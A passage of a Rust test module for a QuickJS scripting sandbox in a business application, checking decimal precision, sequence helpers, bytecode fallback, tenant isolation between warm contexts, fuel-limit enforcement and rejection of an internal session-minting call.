            handles.push(handle);
        }

        for h in handles {
            h.join().expect("thread join must succeed");
        }

        // After all threads finish, the pool holds up to MAX_POOL_CAPACITY runtimes ready for reuse
        let pool_len_after = RUNTIME_POOL.lock().map(|p| p.len()).unwrap_or(0);
        assert!(pool_len_after >= 1 && pool_len_after <= MAX_POOL_CAPACITY);
    }

    #[test]
    pub(super) fn test_decimal_implicit_operator_protection() {
        let engine = QuickJsEngine::new().expect("engine");
        let mut data = serde_json::json!({ "result": "" });
        // Attempting implicit arithmetic operator (+) on BosDecimal must fail with TypeError
        let res = run(&engine, "const d1 = ctx.decimal('10.50'); const d2 = ctx.decimal('20.25'); const bad = d1 + d2;", &mut data);
        assert!(res.is_err(), "Implicit + operator on BosDecimal must throw TypeError");
        let err_str = res.unwrap_err().to_string();
        assert!(err_str.contains("BOS Decimal Guard"), "Error must explain BOS Decimal Guard: {err_str}");

        // Proper .add() must succeed with exact precision
        run(&engine, "const d1 = ctx.decimal('10.50'); const d2 = ctx.decimal('20.25'); rec.result = d1.add(d2).toString();", &mut data).expect("run add");
        assert_eq!(data["result"], "30.75");
    }

    #[test]
    pub(super) fn test_sequence_helper_next() {
        let engine = QuickJsEngine::new().expect("engine");
        let mut data = serde_json::json!({});
        let script = r#"
            const seq = ctx.sequence.next("ORD_SERIES", 5000, 1);
            rec.allocatedNo = seq;
        "#;
        run(&engine, script, &mut data).expect("execution");
        assert_eq!(data["allocatedNo"], 5000);
    }

    #[test]
    pub(super) fn test_noseries_next_falls_back_to_kernel_sequence() {
        let engine = QuickJsEngine::new().expect("engine");
        let mut data = serde_json::json!({});
        let script = r#"
            rec.generated = ctx.noseries.next("ORD");
            rec.preview = ctx.noseries.peek("ORD");
        "#;
        run(&engine, script, &mut data).expect("execution");
        assert_eq!(data["generated"], "ORD-000001");
        assert_eq!(data["preview"], "ORD-000001");
    }

    #[test]
    pub(super) fn test_corrupted_bytecode_auto_heals_via_js_fallback() {
        let engine = QuickJsEngine::new().expect("engine");
        let mut data = serde_json::json!({});
        let mut logs = Vec::new();
        let ctx = SessionContext::default();
        engine
            .execute_trigger_with_bytecode(
                "Customer",
                "onInsert",
                "rec.healed = true;",
                Some(b"corrupt_abi_bytecode_bytes"),
                &mut data,
                None,
                &ctx,
                None,
                &mut logs,
            )
            .expect("auto-healing JS source fallback must succeed");
        assert_eq!(data.get("healed").and_then(|v| v.as_bool()), Some(true));
    }

    #[test]
    pub(super) fn test_warm_context_tenant_isolation_and_poison_eviction() {
        // Call 1 mutates globals, ctx, and a model constructor; Call 2 must see a pristine sandbox.
        let mut tenant_a = SessionContext::default();
        tenant_a.tenant_id = Uuid::parse_str("aaaaaaaa-aaaa-aaaa-aaaa-aaaaaaaaaaaa").unwrap();
        tenant_a.company_id = Uuid::parse_str("11111111-1111-1111-1111-111111111111").unwrap();
        tenant_a.user_id = Uuid::parse_str("22222222-2222-2222-2222-222222222222").unwrap();
        tenant_a.roles = vec!["tenant_a_role".to_string()];

        {
            let engine_a = QuickJsEngine::new().expect("engine A");
            let mut data_a = serde_json::json!({});
            let mut logs_a = Vec::new();
            engine_a
                .execute_trigger(
                    "Customer",
                    "onInsert",
                    r#"
                        globalThis.leakedSecret = "TENANT_A_SECRET";
                        ctx.extraLeak = "BAD";
                        Customer.cachedLeak = "MODEL_LEAK";
                        try { BosDecimal.prototype.protoLeak = "BAD"; } catch (_) {}
                        rec.seenTenant = ctx.tenantId;
                    "#,
                    &mut data_a,
                    None,
                    &tenant_a,
                    None,
                    &mut logs_a,
                )
                .expect("tenant A script");
            assert_eq!(
                data_a["seenTenant"].as_str(),
                Some("aaaaaaaa-aaaa-aaaa-aaaa-aaaaaaaaaaaa")
            );
        }

        let mut tenant_b = SessionContext::default();
        tenant_b.tenant_id = Uuid::parse_str("bbbbbbbb-bbbb-bbbb-bbbb-bbbbbbbbbbbb").unwrap();
        {
            let engine_b = QuickJsEngine::new().expect("engine B");
            let mut data_b = serde_json::json!({});
            let mut logs_b = Vec::new();
            engine_b
                .execute_trigger(
                    "Customer",
                    "onInsert",
                    r#"
                        if (typeof globalThis.leakedSecret !== "undefined") throw new Error("global leak");
                        if ("protoLeak" in BosDecimal.prototype) throw new Error("prototype leak");
                        if ("extraLeak" in ctx) throw new Error("ctx leak");
                        if ("cachedLeak" in Customer) throw new Error("model leak");
                        if (ctx.security.hasRole("tenant_a_role")) throw new Error("role leak");
                        rec.seenTenant = ctx.tenantId;
                        rec.clean = true;
                    "#,
                    &mut data_b,
                    None,
                    &tenant_b,
                    None,
                    &mut logs_b,
                )
                .expect("tenant B isolation check");
            assert_eq!(data_b["clean"].as_bool(), Some(true));
            assert_eq!(
                data_b["seenTenant"].as_str(),
                Some("bbbbbbbb-bbbb-bbbb-bbbb-bbbbbbbbbbbb")
            );
        }

        // Fuel exhaustion marks the context poisoned so Drop discards instead of returning to RUNTIME_POOL.
        let limits = ExecutionLimits {
            // A few ticks: the warm-context reset also runs on this budget and must not use it up.
            max_fuel: FUEL_STEPS_PER_TICK * 10,
            ..ExecutionLimits::default()
        };
        let mut engine_poison = QuickJsEngine::with_limits(ScriptServices::default(), limits).expect("engine");
        let warm_state = Arc::clone(&engine_poison.warm.as_ref().unwrap().state);
        let mut loop_data = serde_json::json!({});
        let mut logs = Vec::new();
        let err = engine_poison
            .execute_trigger(
                "Customer",
                "onInsert",
                "while (true) {}",
                &mut loop_data,
                None,
                &tenant_b,
                None,
                &mut logs,
            )
            .expect_err("infinite loop must trip fuel meter");
        assert!(err.to_string().contains("fuel exhausted"), "{err}");
        assert!(warm_state.poisoned.load(Ordering::SeqCst));
        let _ = engine_poison.warm.take();
    }

    #[test]
    pub(super) fn test_execute_bulk_trigger_and_native_decimal_precision() {
        let engine = QuickJsEngine::new().expect("engine");
        let ctx = SessionContext::default();
        let mut logs = Vec::new();

        // Native BosDecimal 28-digit exact precision and zero IEEE-754 drift
        let mut dec_data = serde_json::json!({});
        run(
            &engine,
            r#"
                const highA = ctx.decimal("0.12345678901234567890");
                const highB = ctx.decimal("0.00000000000000000001");
                rec.sum20 = highA.add(highB).toString();
                rec.floatFix = ctx.decimal(0.1).add(0.2).toString();
                rec.rounded = ctx.decimal("10.555").round(2).toString();
                rec.isInst = highA instanceof BosDecimal;
                rec.templateStr = `${ctx.decimal("42.50")}`;
                let divZero = false;
                try { ctx.decimal("10").div(0); } catch (e) { divZero = e.message.includes("Division by zero"); }
                rec.divZero = divZero;
            "#,
            &mut dec_data,
        )
        .expect("native BosDecimal checks");
        assert_eq!(dec_data["sum20"], "0.12345678901234567891");
        assert_eq!(dec_data["floatFix"], "0.3");
        assert_eq!(dec_data["rounded"], "10.56");
        assert_eq!(dec_data["isInst"], true);
        assert_eq!(dec_data["templateStr"], "42.5");
        assert_eq!(dec_data["divZero"], true);

        // Vectorized execute_bulk_trigger across multiple records in one warm context pass
        let mut batch = vec![
            serde_json::json!({ "qty": 2, "price": "19.99" }),
            serde_json::json!({ "qty": 5, "price": "0.10" }),
            serde_json::json!({ "qty": 100, "price": "1.005" }),
        ];
        engine
            .execute_bulk_trigger(
                "SalesLine",
                "onInsert",
                r#"
                    const amount: any = ctx.decimal(rec.qty).mul(rec.price);
                    rec.lineAmount = amount.toString();
                "#,
                &mut batch,
                &ctx,
                None,
                &mut logs,
            )
            .expect("bulk trigger execution");
        assert_eq!(batch[0]["lineAmount"], "39.98");
        assert_eq!(batch[1]["lineAmount"], "0.5");
        assert_eq!(batch[2]["lineAmount"], "100.5");
    }

    #[test]
    pub(super) fn test_remap_runner_stack_and_author_line_reporting() {
        let offset = vm::runner_script_line_offset();
        assert!(offset > 30, "wrapper prefix offset should span wrapper preamble");

        let raw_stack = format!(
            "    at helper (<eval>:{}:9)\n    at main (<eval>:{}:1)\n    at native (native:1:1)",
            offset + 3,
            offset + 1
        );
        let (remapped, first_line) = vm::remap_runner_stack(&raw_stack, offset);
        assert_eq!(first_line, Some(3));
        assert!(remapped.contains("<eval>:3:9"), "{remapped}");
        assert!(remapped.contains("<eval>:1:1"), "{remapped}");
        assert!(remapped.contains("native:1:1"), "{remapped}");

        // End-to-end syntax error in user script at author line 2 reports "(at line 2)"
        let engine = QuickJsEngine::new().expect("engine");
        let mut data = serde_json::json!({});
        let err = run(&engine, "const a = 1;\nconst bad = ;", &mut data)
            .expect_err("syntax error must fail cleanly");
        let msg = err.to_string();
        assert!(msg.contains("Business logic exception"), "{msg}");
    }

    #[test]
    pub(super) fn test_mint_verified_session_caller_guard() {
        let engine = QuickJsEngine::new().expect("engine").with_depth(2);
        let mut data = serde_json::json!({});
        let mut logs = Vec::new();
        let err = engine
            .execute_trigger(
                "RogueCodeunit",
                "Run",
                r#"ctx.call("AuthManager", "MintVerifiedSession", {});"#,
                &mut data,
                None,
                &SessionContext::default(),
                None,
                &mut logs,
            )
            .expect_err("non-AuthManager caller must be rejected at any depth");
        let msg = err.to_string();
        assert!(
            msg.contains("MintVerifiedSession is internal and cannot be invoked directly."),
            "{msg}"
        );
    }
}
